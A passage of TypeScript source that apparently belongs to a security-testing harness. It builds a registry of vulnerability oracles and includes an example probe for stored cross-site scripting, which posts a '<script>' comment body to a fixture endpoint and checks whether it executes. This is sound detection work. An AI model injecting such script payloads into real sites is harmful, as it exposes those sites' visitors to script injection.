      'xss_reflected / xss_dom plant nothing: the probe URL / fragment carries the payload, else it is ' +
      'judged xss_stored. Stored control: the same URL visited before the write.',
    modes: [
      {
        spec: 'browser_exec_attested_visit attested_visit | +witness | probe control',
        ex: `const n = kovo.mint('browserExecNonce')
const call = "__kovoAttestExecution('" + n + "')"
const twin = await kovo.browser.visit(b.id, '/fixture-a/comments', { attestationNonce: n, role: 'control' })
await kovo.http(a.id, 'POST /fixture-a/comments', { json: { body: '<script>' + call + '</script>' } })
const probe = await kovo.browser.visit(b.id, '/fixture-a/comments', { attestationNonce: n, role: 'probe' })
console.log('attested', String(probe.c8Attested && twin.c8Attested))`,
      },
    ],
  },
]

function compileV8Mode(r: V8ModeRow, personas: PersonaPairing): V8FamilyModeSpec {
  const m = compileMode(r, personas)
  for (const role of [r.control, r.probe])
    if (!m.requiredRoles.includes(role))
      throw new TypeError(
        `oracle-spec-registry: v8 row "${r.spec}": ${role} is not a required role`,
      )
  return Object.freeze({
    ...m,
    controlRoles: Object.freeze([r.control]),
    probeRole: r.probe,
    kernelSubRule: r.kernelSubRule,
  })
}

function compileRegistry(): readonly OracleSpec[] {
  const names = new Set<string>()
  const dialectIds = new Set<string>()
  const claim = (set: Set<string>, n: string, what: string): void => {
    if (set.has(n)) throw new TypeError(`oracle-spec-registry: duplicate ${what} "${n}"`)
    set.add(n)
  }
  const routes = ROUTE_ROWS.map(({ route, modes, aliases = [], ...rest }): RouteOracleSpec => {
    const { personas, ...row } = rest
    const [canonicalName, settlement, kernelVulnClass] = route
    const kind = SETTLEMENT_KINDS.find(k => k === settlement)
    if (!kind || words(route.join(' ')).length !== route.length)
      throw new TypeError(`oracle-spec-registry: malformed route head "${route.join(' ')}"`)
    for (const n of [canonicalName, ...aliases]) claim(names, n, 'oracle name')
    // Load-time invariant: every route documents >= 1 runnable mode contract (help, kovo.d.ts, preflight --mode).
    if (modes.length === 0)
      throw new TypeError(`oracle-spec-registry: route "${canonicalName}" declares no mode row`)
    const compiled = modes.map(m => compileMode(m, m.personas ?? personas))
    for (const m of compiled) claim(dialectIds, m.dialectId, 'dialect id')
    return Object.freeze({
      ...row,
      personas,
      kind: 'route',
      canonicalName,
      settlement: kind,
      kernelVulnClass,
      aliases: Object.freeze([...aliases]),
      modes: compiled,
    })
  })
  const v8 = REGISTERED_V8_FAMILIES.map((family): V8FamilyOracleSpec => {
    claim(names, family, 'oracle name')
    const summary = `Kernel v8 family: settles by exact id "${family}" via the kernel v8 handler.`
    const pairing = V8_PERSONAS[family] ?? 'any'
    const modes = (V8_MODE_ROWS[family] ?? []).map(m => compileV8Mode(m, pairing))
    for (const m of modes) claim(dialectIds, m.dialectId, 'dialect id')
    return Object.freeze({
      kind: 'v8_family',
      canonicalName: family,
      summary,
      modes: Object.freeze(modes),
    })
  })
  return Object.freeze([...routes, ...v8])
}

/** Every routable oracle (routes, in routing-table order) followed by the registered kernel v8 families. */
export const ORACLE_SPEC_REGISTRY: readonly OracleSpec[] = compileRegistry()

/** The route specs of `ORACLE_SPEC_REGISTRY`, in routing-table order. */
export const ROUTE_ORACLE_SPECS: readonly RouteOracleSpec[] = Object.freeze(
  ORACLE_SPEC_REGISTRY.filter((s): s is RouteOracleSpec => s.kind === 'route'),
)

/** The `ORACLE_SPEC_REGISTRY` spec of a registered kernel v8 family named exactly (case-insensitive), else `null`. */
export function v8FamilySpecOf(oracle: string): V8FamilyOracleSpec | null {
  const name = oracle.trim().toLowerCase()
  return (
    ORACLE_SPEC_REGISTRY.find(
      (s): s is V8FamilyOracleSpec => s.kind === 'v8_family' && s.canonicalName === name,
    ) ?? null
  )
}
